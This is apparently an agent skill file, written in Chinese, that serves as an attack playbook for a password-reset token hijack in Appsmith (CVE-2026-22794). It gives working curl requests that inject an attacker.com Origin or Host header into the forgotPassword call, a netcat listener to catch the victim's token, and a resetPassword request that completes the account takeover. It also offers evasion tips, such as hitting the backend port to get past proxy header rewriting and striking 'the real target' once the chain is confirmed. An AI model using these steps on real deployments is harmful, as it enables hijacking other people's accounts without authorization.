---
name: appsmith-reset-token-hijack
aliases: ["低代码平台改密码被劫持", "重置密码链接被跨域拿走", "改密码的token被抢了", "低代码后台重置链接被盗"]
description: "Use when Appsmith 密码重置 token 被 Origin 劫持。"
version: 1.0.0
tags: [appsmith, lowcode, forgotpassword, password-reset, token-hijack, origin-header, origin-injection, baseurl, userpassworddto, account-takeover, cwe-640, 22794, 9.1]
---

# Appsmith 密码重置 token 劫持（CVE-2026-22794）

CVSS 9.1 · CWE-640

## 根因

```java
// 密码重置流程里
userPasswordDTO.setBaseUrl(originHeader);   // ← Origin 头直接当 baseUrl 用
```

发重置邮件时不校验 Origin/Referer，直接用请求头里的值拼链接。

## 完整链

```
1. POST /api/v1/users/forgotPassword
   Origin: https://attacker.com
   {"email":"victim@corp.com"}
2. Appsmith 发邮件 → https://attacker.com/user/resetPassword?token=<REAL_TOKEN>
3. 受害者点开 → token 送到攻击者服务器
4. 攻击者拿去 POST /api/v1/users/resetPassword
   {"token":"<REAL_TOKEN>","password":"<NEW>"} → 账号接管
```

## 打法

```bash
# 1) 先确认目标开邮件重置（默认开）
curl -sk -X POST 'https://T/api/v1/users/forgotPassword' \
  -H 'Content-Type: application/json' \
  -H 'Origin: https://attacker.com' \
  -d '{"email":"victim@corp.com"}'

# 2) 监听自己的域名收 token
#    python3 -m http.server 80  或 nc -lvnp 80

# 3) 拿到 token 后改密码（不需要 origin）
curl -sk -X POST 'https://T/api/v1/users/resetPassword' \
  -H 'Content-Type: application/json' \
  -d '{"token":"<TOKEN>","password":"<NEW>"}'
```

## 判据

**L1**：`forgotPassword` 回 200，且自己服务器收到带 `resetPassword?token=` 的请求 → 链成立。
**L2**：拿 token 调 `resetPassword` 回 200 → 账号接管完成。

注意 L1 需要**受害者真的点开邮件**。不想等就用第二个变体：

```bash
# 变体：Host 头注入（若反代不校验 Host）
curl -sk -X POST 'https://T/api/v1/users/forgotPassword' \
  -H 'Host: attacker.com' -H 'Content-Type: application/json' \
  -d '{"email":"victim@corp.com"}'
```

## 坑

- 默认只有 `admin` 账号绑了邮箱；普通用户要先去 `/api/v1/users/me` 看 email 字段是否为空。
- Appsmith 默认不强制邮箱验证 → 可以直接给自己注册的账号试，**先验证链路再打真目标**。
- 某些版本只认 `Referer` 不认 `Origin`，两个都发。
- 反代如果写了 `proxy_set_header Origin`，注入会被覆盖 → 直接打后端端口（常 8080）。
- token 有效期短（默认 10 分钟），拿到就得马上用。

## 关联

`account-recovery-flow-mining`、`admin-credential-hunt`、`2026-multi-product-1day-pack`。
